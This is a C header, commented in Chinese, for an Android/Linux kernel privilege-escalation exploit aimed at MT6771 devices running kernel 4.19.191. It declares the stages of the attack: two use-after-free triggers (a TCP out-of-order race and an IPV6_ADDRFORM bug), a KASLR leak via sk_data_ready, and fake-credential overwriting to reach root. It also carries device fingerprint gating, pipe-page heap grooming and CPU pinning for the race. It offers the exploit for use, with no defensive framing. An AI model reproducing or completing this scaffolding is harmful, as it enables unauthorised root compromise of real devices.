/* uar.h — UAR ARM64 移植骨架公共定义
 * 目标：MT6771 / 4.19.191 / B-slot（zyb419_uar_offsets.h 为实测偏移）
 */
#ifndef UAR_H
#define UAR_H

#ifndef _GNU_SOURCE
#define _GNU_SOURCE
#endif
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <sys/mman.h>
#include <sys/ioctl.h>
#include <sys/syscall.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include <linux/if.h>
#include <sched.h>

#include "zyb419_uar_offsets.h"

/* ---- 目标环境指纹（B 槽门控，与 zyb_local.sh 一致） ---- */
#define TARGET_UNAME        "4.19.191"
#define TARGET_BUILD_HOST   "8b0fea93c9a3"
#define TARGET_SLOT         "_b"

/* ---- IPV6_ADDRFORM（143466 触发面） ---- */
#ifndef IPV6_ADDRFORM
#define IPV6_ADDRFORM 1
#endif

/* ---- 运行时基址（KASLR 绕过后由 leak.c 填充） ---- */
struct uar_state {
    uint64_t kimage_text_base;   /* 实际内核基址（含 KASLR 偏移） */
    uint64_t sock_def_readable;  /* 泄露到的 sk_data_ready 值 */
    uint64_t current_cred;       /* 本进程 cred 地址 */
    int      cpu_count;
    int      stage;              /* 0=init 1=triggered 2=leaked 3=rooted */
};

extern struct uar_state g_state;

/* ---- 三段式骨架接口 ---- */
int uar_trigger_143204(void);   /* ofo UAF：listen+shutdown+connect 角色转换 */
int uar_trigger_143466(void);   /* pinet6 UAF：IPV6_ADDRFORM 转族后 listen */
int uar_leak_kaslr(void);       /* 经 UAF 读 sk->sk_data_ready → 内核基址 */
int uar_land_cred(void);        /* 复用 e 的 cred 落地（uid/caps/security） */

/* ---- 跨模块状态（uaf_143204.c / leak.c 共享） ---- */
extern int      g_victim_fd;    /* race OK 后的 victim（悬挂 root 持有者） */
extern int      g_q_fd;
extern int      g_old_fd;
extern unsigned g_victim_ooo;
extern int      g_race_old_cpu; /* old 线程所在 CPU（V 在该 CPU 上被释放） */
extern int      g_race_q_cpu;   /* q 车道所在 CPU（L/V fclone 分配地） */
extern int      g_aux_tx;       /* aux pair（leak 用） */
extern int      g_aux_rx;
extern uint64_t g_kaslr_slide;
extern uint64_t g_leak_pipe_page;   /* leak 读到的 pipe_buffer[0].page */
extern int      g_leak_pipes_alive; /* leak 成功后 pipe 保留（fake cred 寄居页） */

/* land 路径 B：fake skb+cred 放在 pipe 数据页内固定偏移处 */
#define UAR_FAKE_PAGE_OFF 0x400U
void uar_build_fake_cred(unsigned char *dst, uint64_t slide);
void uar_leak_retire_pipes(void);
extern unsigned g_filter_len;   /* 热 cBPF 实际长度（按 optmem_max 自适应） */

struct sock_filter;
struct sock_filter *uar_build_hot_filter(void);  /* uaf_143204.c */
int uar_make_aux_pair(const struct sock_filter *filter, struct sockaddr_in *bound_out);

/* pin CPU / 竞态辅助 */
static inline void uar_pin_cpu(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
}

/* 调试日志 */
#define UAR_LOG(fmt, ...) \
    fprintf(stderr, "[uar:%s:%d] " fmt "\n", __func__, __LINE__, ##__VA_ARGS__)

#endif /* UAR_H */
